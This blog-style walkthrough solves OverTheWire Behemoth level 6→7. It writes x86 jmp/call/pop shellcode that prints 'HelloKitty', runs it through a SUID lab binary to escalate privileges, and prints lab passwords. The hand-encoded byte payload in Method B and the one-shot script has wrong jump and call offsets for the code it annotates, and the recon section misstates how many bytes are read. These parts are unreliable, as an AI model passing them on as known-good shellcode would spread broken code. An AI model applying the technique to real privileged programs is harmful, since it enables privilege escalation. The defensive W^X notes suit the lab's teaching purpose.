---
title: "OverTheWire Behemoth — Level 6 → 7"
description: "A step by step tutorial for OverTheWire Behemoth Level 6 → 7."
pubDate: "2024-10-07"
slug: "overTheWire-Behemoth-Level-6-to-7"
category: "Pwn"
series: "behemoth"
seriesOrder: 7
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "shellcode", "reverse-engineering", "gdb", "xor", "suid"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth7.html"
comments: true
readingTime: 5
---

## Login

Log in as **behemoth6** using the password you obtained from Level 5 → 6.

```bash
ssh behemoth6@behemoth.labs.overthewire.org -p 2221
# password: mayiroeche
```

---

## Task

You’ll find two binaries in `/behemoth/`:

* `behemoth6` — the challenge
* `behemoth6_reader` — a helper the challenge runs

`behemoth6` reads **raw bytes** from a file named **`shellcode.txt`**, asks the reader to execute them, and expects its **output to equal the exact string `HelloKitty`**. If it matches, you’re promoted to **behemoth7**.

Your job: write **position-independent 32-bit shellcode** that prints `HelloKitty` to **stdout**, save the raw bytes to `shellcode.txt`, then run the challenge.

---

## A little bit of Theory

Unlike classic buffer-overflow challenges where you hijack `EIP` yourself, `behemoth6` intentionally executes whatever raw machine bytes you hand to its helper binary (`behemoth6_reader`) via a function pointer, then reads the child process's `stdout` over a pipe opened with `popen()`.

```text
  behemoth6 (SUID behemoth7)
      │
      ├── popen("/behemoth/behemoth6_reader", "r")
      │        │
      │        └── reads shellcode.txt into memory ─▶ casts buffer to void(*)() ─▶ runs your bytes
      │                 │
      │                 └── int 0x80 (sys_write fd=1) ──▶ "HelloKitty" (10 bytes, no '\n')
      │
      ├── fread(buf, 10, 1, pipe) ──▶ compares exact 10 bytes against "HelloKitty"
      └── match == 0 ──▶ drops into /bin/sh as behemoth7!
```

* **Position-independent code (PIC):** Because `behemoth6_reader` reads your raw bytes into a heap/stack buffer whose exact address varies across runs and environments, your machine instructions cannot hardcode an absolute memory address for `"HelloKitty"`.
* **The `jmp / call / pop` trick:** On 32-bit x86 (which lacks x86-64's `RIP`-relative addressing), jumping forward to a `call` instruction right before your string makes the CPU push the return address—which happens to be the exact runtime address of `"HelloKitty"`—onto the stack. The target label immediately executes `pop ecx`, handing `sys_write` a valid buffer pointer regardless of where the loader placed your code.
* **Linux 32-bit `int 0x80` syscall ABI:**
  * `sys_write` (`eax = 4`): `ebx = 1` (`stdout`), `ecx = ptr`, `edx = 10` (exact byte count).
  * `sys_exit` (`eax = 1`): `ebx = 0` (clean exit status so `behemoth6_reader` doesn't segfault after returning from `write` and corrupt the pipe!).
* **Why `xor reg, reg` + 8-bit `mov`:** Clearing `eax`, `ebx`, and `edx` with `xor` and loading small constants via `mov al, 4` / `mov dl, 10` keeps the payload compact and avoids embedded `0x00` null bytes (a good habit whenever bytes might pass through C string routines).
* **Companion static checks:** Before testing against the live SUID binary, inspect your assembled bytes with `ndisasm -b32 shellcode.txt` or `objdump -D -b binary -m i386 shellcode.txt` to confirm there are zero unexpected opcodes or off-by-one relative jump offsets.

**We’ll output exactly 10 bytes:** `HelloKitty`

**Further reading:**

* Linux x86 syscall table (`int 0x80` vs x86-64 `syscall`)
* Position-independent x86 patterns (`jmp/call/pop` and `call $+5`)
* NASM (`-f bin`) & `ndisasm` manuals for inspecting flat binary payloads

---

## Solution

### 1) Recon (why we need shellcode that prints)

```bash
cd /behemoth
./behemoth6
# Incorrect output.

ltrace ./behemoth6
# popen("/behemoth/behemoth6_reader","r") ...
# fread(..., 10, 1, ...)              # reads 10 bytes from shellcode.txt
# strcmp("...reader output...", "HelloKitty")  # compares to target
# -> "Incorrect output."
```

So `behemoth6_reader` loads and runs **exactly 10 bytes** of shellcode from `shellcode.txt` and pipes **its output** back to `behemoth6`, which then compares to `"HelloKitty"`.

> Therefore our shellcode must *print* `HelloKitty` (10 bytes, no newline) to **stdout** and then exit cleanly.

---

### 2) Write minimal x86 (32-bit) shellcode

Create an assembly file:

```bash
mkdir -p /tmp/barfoo && cd /tmp/barfoo
cat > HelloKitty.asm <<'ASM'
BITS 32

; jmp/call/pop to get EIP-relative pointer to the string
jmp short string

code:
  pop ecx            ; ECX -> "HelloKitty"
  xor eax, eax
  mov al, 4          ; sys_write
  xor ebx, ebx
  inc ebx            ; ebx = 1 (stdout)
  xor edx, edx
  mov dl, 10         ; length("HelloKitty") = 10
  int 0x80           ; write(1, "HelloKitty", 10)

  mov al, 1          ; sys_exit
  dec ebx            ; ebx = 0
  int 0x80

string:
  call code
  db "HelloKitty"
ASM
```

Quick sanity check (optional):

```bash
nasm -f elf32 -o hk.o HelloKitty.asm && ndisasm -b32 HelloKitty.asm >/dev/null
# Or just disassemble assembled code:
nasm -f bin -o hk.bin HelloKitty.asm
ndisasm -b32 hk.bin | head
```

---

### 3) Produce **raw bytes** as `shellcode.txt`

You need raw machine bytes in the file *exactly as read*—no ELF headers, no ASCII. Two easy ways:

**Method A (recommended): assemble flat binary directly**

```bash
# Flat binary (no headers) straight into the file the program expects
nasm -f bin HelloKitty.asm -o shellcode.txt
chmod 777 shellcode.txt
```

**Method B (alternative): write bytes with Python**
If you prefer to paste bytes, you can extract them with `ndisasm` or grab a known-good blob. One classic encoding of the code above is:

```bash
python3 - <<'PY'
import sys
# jmp/call/pop + sys_write("HelloKitty",10) + sys_exit(0)
payload = (
    b"\xeb\x19"              # jmp short +0x19
    b"\x59"                  # pop ecx
    b"\x31\xc0"              # xor eax,eax
    b"\xb0\x04"              # mov al,4        (sys_write)
    b"\x31\xdb"              # xor ebx,ebx
    b"\x43"                  # inc ebx         (stdout)
    b"\x31\xd2"              # xor edx,edx
    b"\xb2\x0a"              # mov dl,10       (len)
    b"\xcd\x80"              # int 0x80        (write)
    b"\xb0\x01"              # mov al,1        (sys_exit)
    b"\x4b"                  # dec ebx         (status=0)
    b"\xcd\x80"              # int 0x80        (exit)
    b"\xe8\xe2\xff\xff\xff"  # call code (back 0x1d to 'pop ecx')
    b"HelloKitty"            # the string (10 bytes)
)
open("shellcode.txt","wb").write(payload)
print("Wrote", len(payload), "bytes to shellcode.txt")
PY
chmod 777 shellcode.txt
```

> Either method yields a **raw** `shellcode.txt` whose first bytes are executable machine code.

---

### 4) Run the challenge

```bash
cd /behemoth
./behemoth6
# Correct.
# (SUID switches you)
whoami
# behemoth7
cat /etc/behemoth_pass/behemoth7
# baquxouaf
```

---

## Password

> This is the password from my run; if yours differs, use the one your terminal printed.

```
baquxouaf
```

---

## Troubleshooting

* **“Incorrect output.”**
  Your shellcode didn’t print *exactly* `HelloKitty` (10 bytes, no newline). Ensure `edx=10` and you didn’t append `\n`.
* **`behemoth6_reader: Couldn't open shellcode.txt`**
  Create the file in the directory where `behemoth6` expects (your **current working directory**). Name must be **`shellcode.txt`** and be **readable**.
* **No change in user / still `behemoth6`**
  The program prints “Correct.” only when output matches; otherwise no SUID effect. Re-check the bytes in `shellcode.txt`.
* **Assembling with the wrong format**
  Use **flat binary** (`-f bin`) if assembling with NASM straight to the file. If you produce an ELF (`-f elf32`), that won’t work—`behemoth6_reader` expects raw bytes, not an executable.
* **Accidentally wrote ASCII**
  Don’t `echo` hex strings. Either assemble with NASM to a **binary** or write bytes with Python opened in **binary** mode.
* **Why `sys_exit` matters even after printing `HelloKitty`:** If your flat binary falls off the end into garbage bytes after `int 0x80` (`write`), `behemoth6_reader` crashes with `SIGSEGV` or `SIGILL`. Calling `sys_exit(0)` guarantees a clean pipe EOF so `behemoth6`'s `fread()` reads all 10 bytes deterministically.

---

## Defensive Takeaway: W^X and Executing Untrusted Data

`behemoth6_reader` only works because this educational lab intentionally disables modern memory protections so a writable data buffer can be jumped to as executable instructions. On modern Linux systems, that entire primitive is blocked at both hardware and kernel levels:

* **NX / DEP (`W^X` — Write XOR Execute):** Modern x86/ARM page tables mark stack and heap pages as non-executable (`NX` bit set in the PTE), so jumping into a `malloc()` or stack buffer read from disk raises an immediate hardware `SIGSEGV` instead of running instructions. Verify this on any ELF with `readelf -l <binary> | grep GNU_STACK` (`RW` vs `RWE`).
* **Relative path & helper-process hygiene:** Notice that `behemoth6` also loads `shellcode.txt` from the attacker-controlled current working directory and executes a helper via `popen()`. Privileged programs should never trust `cwd`, should isolate untrusted plugins in a `seccomp-bpf` sandbox without `PROT_EXEC` mappings, and should validate strict allowlists before granting elevated transitions.

---

## Copy-paste quick run (one shot)

```bash
# 0) Login
ssh behemoth6@behemoth.labs.overthewire.org -p 2221
# password: mayiroeche

# 1) Make shellcode file (Python method)
cd /tmp && mkdir -p barfoo && cd barfoo
python3 - <<'PY'
import sys
payload = (
    b"\xeb\x19\x59\x31\xc0\xb0\x04\x31\xdb\x43\x31\xd2\xb2\x0a\xcd\x80"
    b"\xb0\x01\x4b\xcd\x80\xe8\xe2\xff\xff\xffHelloKitty"
)
open("shellcode.txt","wb").write(payload)
PY
chmod 777 shellcode.txt

# 2) Run challenge
cd /behemoth
cp /tmp/barfoo/shellcode.txt .
./behemoth6
whoami
cat /etc/behemoth_pass/behemoth7
```

---

**Congrats 🎉** You wrote and delivered **position-independent x86 shellcode** that prints an exact string, passed the check, and escalated to **behemoth7**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
